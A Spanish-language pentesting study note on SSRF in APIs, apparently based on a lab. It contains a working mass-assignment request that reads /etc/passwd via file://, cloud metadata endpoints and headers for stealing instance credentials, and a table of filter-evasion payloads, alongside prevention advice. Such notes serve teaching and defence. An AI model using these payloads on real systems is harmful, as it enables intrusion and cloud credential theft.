---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - API
  - Server-Side/SSRF
Descripción: "SSRF cuando el parámetro es un fileURI y no una URL: la cadena con mass assignment, los endpoints de metadatos de los tres cloud y el repertorio de evasión"
Fecha de actualización: 2026-12-23
Nota previa: "[[06 - Unrestricted Access to Sensitive Business Flows (API6)]]"
Nota siguiente: "[[08 - Security Misconfiguration (API8)]]"
Area: "[[API Attacks.base|API Attacks]]"
---

Una API es vulnerable a [[00 - Introducción a los ataques server-side|`SSRF`]] (Server-Side Request Forgery, también *XSPA*) si <mark style="background: #ADCCFFA6;">usa entrada controlada por el usuario para pedir recursos remotos o locales sin validarla</mark>. El atacante convierte el servidor en su proxy y alcanza destinos que el firewall o la VPN le niegan. `CWE-918`.

Lo que hace interesante el caso del laboratorio es que <mark style="background: #FFB8EBA6;">el parámetro vulnerable no es una URL de usuario: es un campo interno que solo se vuelve controlable encadenando un mass assignment</mark>. Es el patrón que más se escapa en los pentests de API.

# El caso base: mass assignment → SSRF por `file://`

Como supplier con `SupplierCompanies_Update` + `SupplierCompanies_UploadCertificateOfIncorporation`, al subir un certificado la API guarda su ruta con esquema `file://`, y `/api/v1/supplier-companies/current-user` la expone en `certificateOfIncorporationPDFFileURI`.

El detalle explotable: `PATCH /api/v1/supplier-companies` acepta `CertificateOfIncorporationPDFFileURI`, un campo que <mark style="background: #FFB8EBA6;">solo debería fijar el endpoint de subida</mark> ([[03 - Broken Object Property Level Authorization (API3)|mass assignment / CWE-915]]).

```http
PATCH /api/v1/supplier-companies HTTP/1.1
Authorization: Bearer <JWT>
Content-Type: application/json

{ "CertificateOfIncorporationPDFFileURI": "file:///etc/passwd" }
```

Como el backend no valida la ruta, `GET /api/v1/supplier-companies/{ID}/certificates-of-incorporation` devuelve el contenido en `base64`:

```shell-session
$ echo "cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaAo..." | base64 -d
root:x:0:0:root:/root:/bin/bash
```

<mark style="background: #FF5582A6;">Lectura arbitraria de ficheros locales</mark>. La cadena: **mass assignment → SSRF → local file read**.

```mermaid
flowchart LR
    A["PATCH: fileURI =<br>file:///etc/passwd<br>(mass assignment)"] --> B["Backend no valida<br>la ruta ni el esquema"]
    B --> C["GET certificate<br>lee y devuelve"]
    C --> D[("/etc/passwd<br>en base64")]
```

> [!important]+ `file://` no es *path traversal*
> Se confunden porque el resultado es el mismo. La diferencia: el *path traversal* abusa de la **concatenación** de rutas (`../../etc/passwd` dentro de una base fija) y se mitiga normalizando; esto abusa del **cliente HTTP**, que acepta esquemas que nadie quiso habilitar. Que `libcurl` soporte `file://`, `gopher://` y `dict://` es una propiedad del cliente, no del código. Por eso la mitigación es una **allowlist de esquemas**, no un `path.normalize()`.

# Dónde buscar SSRF en una API

Cualquier entrada que el servidor vaya a **resolver**, se llame URL o no:

| Funcionalidad | Parámetro típico |
| - | - |
| Webhooks y callbacks | `callbackUrl`, `notifyUrl`, `redirect_uri` |
| "Importar desde URL" | `url`, `source`, `importFrom` |
| Avatares e imágenes remotas | `imageUrl`, `avatarUrl` |
| Generación de PDF o capturas | HTML con `<img src>`, `<iframe>`, CSS `@import` |
| Validadores y *health checks* | `host`, `endpoint`, `target` |
| Integraciones configurables | <mark style="background: #FFB86CA6;">`apiBaseUrl`, `samlMetadataUrl`, `jwksUri`, `issuer`</mark> |
| **Campos internos de ruta** | `fileURI`, `storagePath`, `templatePath` — vía mass assignment |
| Proxies de descarga | `/api/v1/files?path=` |
| Documentos XML | Entidades externas ([[14 - Introducción a XXE\|XXE]]) |

La fila de las integraciones es la más jugosa en SaaS: un `jwksUri` o un `samlMetadataUrl` configurable por el tenant es un SSRF **de diseño**, y además se alcanza desde el panel de administración del propio cliente.

# Metadatos cloud: los endpoints exactos

Es el objetivo nº1 de un SSRF con `http://`, porque devuelve **credenciales**. Los valores verificados contra la documentación de cada fabricante (2026-12-23):

| Plataforma | Endpoint | Requisito |
| - | - | - |
| **AWS IMDSv1** | `http://169.254.169.254/latest/meta-data/` | Ninguno: `GET` directo |
| **AWS IMDSv2** | Igual, pero antes: `PUT http://169.254.169.254/latest/api/token` con `X-aws-ec2-metadata-token-ttl-seconds: 21600`, y luego `X-aws-ec2-metadata-token: <token>` | <mark style="background: #8000E1A6;">Exige `PUT` y cabecera: un SSRF que solo hace `GET` no llega</mark> |
| **AWS (IPv6)** | `http://[fd00:ec2::254]/latest/meta-data/` | Útil si el filtro solo bloquea la IPv4 |
| **ECS task role** | `http://169.254.170.2` + la ruta de `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` (o la URL completa de `AWS_CONTAINER_CREDENTIALS_FULL_URI`) | Sin cabecera. **Otra IP**, que los filtros suelen olvidar |
| **GCP** | `http://metadata.google.internal/` o `http://169.254.169.254/` | `Metadata-Flavor: Google` |
| **Azure** | `http://169.254.169.254/metadata/instance?api-version=2025-04-07` | `Metadata: true`, y **sin** `X-Forwarded-For` |

Tres consecuencias operativas:

- **IMDSv2 no es inmune**: lo es frente a un SSRF que solo emite `GET` sin cabeceras. Si el parámetro vulnerable alimenta a un cliente HTTP donde controlas método y cabeceras (muchos webhooks y proxies lo permiten), IMDSv2 cae igual. Y el *hop limit* a 1 es lo que de verdad protege a un contenedor.
- **Azure exige ausencia de `X-Forwarded-For`**: un SSRF que atraviesa un proxy que añade esa cabecera **falla**. Si recibes `400`, esa suele ser la causa, no un filtro.
- **La IP de ECS es distinta** (`169.254.170.2`), y las reglas que bloquean "169.254.169.254" la dejan pasar.

Qué hacer con las credenciales obtenidas —y cómo medir el alcance del rol sin salirse del alcance autorizado— está en [[06 - De la SSRF al compromiso de la cuenta cloud]]. En Kubernetes, el equivalente es el token de la *service account* montado en el pod y la API del *kubelet*.

# SSRF a ciegas

Cuando la respuesta no vuelve (el caso habitual en webhooks), hay que instrumentar el canal fuera de banda:

- **Burp Collaborator** o **`interactsh`**: un dominio que registra DNS y HTTP. <mark style="background: #FFB8EBA6;">La resolución DNS sola ya confirma el SSRF</mark>, aunque el egress HTTP esté bloqueado; y es la señal que sobrevive a casi cualquier filtro, porque resolver un nombre pasa antes que cualquier validación de IP.
- **Diferencial de tiempos** para el escaneo de puertos: puerto cerrado → error inmediato; filtrado → timeout largo. Con 20 puertos y una tabla de tiempos se mapea la red interna sin ver una sola respuesta.
- **Códigos y tamaños de error** distintos según el destino, aunque el cuerpo no se devuelva.

# Evasión de filtros

Cuando hay una blocklist (lo habitual, y lo equivocado):

| Técnica | Ejemplo |
| - | - |
| Representaciones de la IP | `http://2852039166/`, `http://0251.0376.0251.0376/`, `http://0x7f.1/` |
| Localhost alternativo | `http://127.1/`, `http://0/`, `http://[::1]/`, `http://127.0.0.1.nip.io/` |
| DNS que resuelve a interno | Un dominio propio con registro `A` a `169.254.169.254` |
| **Redirección** | Un `302` tuyo hacia el destino interno: el filtro valida la primera URL |
| **DNS rebinding** | TTL 0: valida una IP, conecta a otra ([[00 - Introducción a DNS Rebinding\|rebinding]]) |
| Confusión del parser de URL | `http://expected.com@169.254.169.254/`, `http://169.254.169.254#.expected.com/` |
| Esquemas alternativos | `gopher://` para hablar TCP crudo (Redis, SMTP), `dict://` |

El repertorio completo y los casos límite, en [[05 - Evasión de defensas SSRF]].

# Prevención

- **Allowlist de esquemas** (`https` y poco más) y **de destinos**, nunca blocklist de IPs.
- **Resolver el nombre, validar la IP y conectar a esa misma IP** (evita el rebinding), rechazando los rangos privados, *link-local* (`169.254.0.0/16`), loopback y `100.64.0.0/10`.
- **No seguir redirecciones**, o revalidar cada salto.
- En el caso del laboratorio: el campo de ruta **no debe ser escribible** por el cliente, y el endpoint que sirve ficheros debe estar confinado a su carpeta como **segunda capa**.
- **Egress controlado** desde la red: el servicio que hace *fetch* sale por un proxy con allowlist, no directamente.
- **IMDSv2 obligatorio** con *hop limit* 1, y bloqueo del acceso a IMDS desde los contenedores (`ECS_AWSVPC_BLOCK_IMDS` en ECS).

Siguiente: [[08 - Security Misconfiguration (API8)|Security Misconfiguration]], que incluye la SQLi del laboratorio.

## Fuentes

- OWASP — [API7:2023 Server Side Request Forgery](https://owasp.org/API-Security/editions/2023/en/0xa7-server-side-request-forgery/) · [SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- MITRE — [CWE-918](https://cwe.mitre.org/data/definitions/918.html)
- Endpoints de metadatos verificados el 2026-12-23: AWS — [Retrieve instance metadata](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instancedata-data-retrieval.html) (`PUT /latest/api/token`, `X-aws-ec2-metadata-token`) y [Task IAM roles](https://docs.aws.amazon.com/AmazonECS/latest/developerguide/task-iam-roles.html) · Azure — [Instance Metadata Service](https://learn.microsoft.com/azure/virtual-machines/instance-metadata-service) (`Metadata: true`, sin `X-Forwarded-For`) · Google — [Querying metadata](https://docs.cloud.google.com/compute/docs/metadata/querying-metadata) (`Metadata-Flavor: Google`)
- PortSwigger — [SSRF](https://portswigger.net/web-security/ssrf) · [interactsh](https://github.com/projectdiscovery/interactsh)
- HTB Academy — *API Attacks* (borrador de partida, 2024)
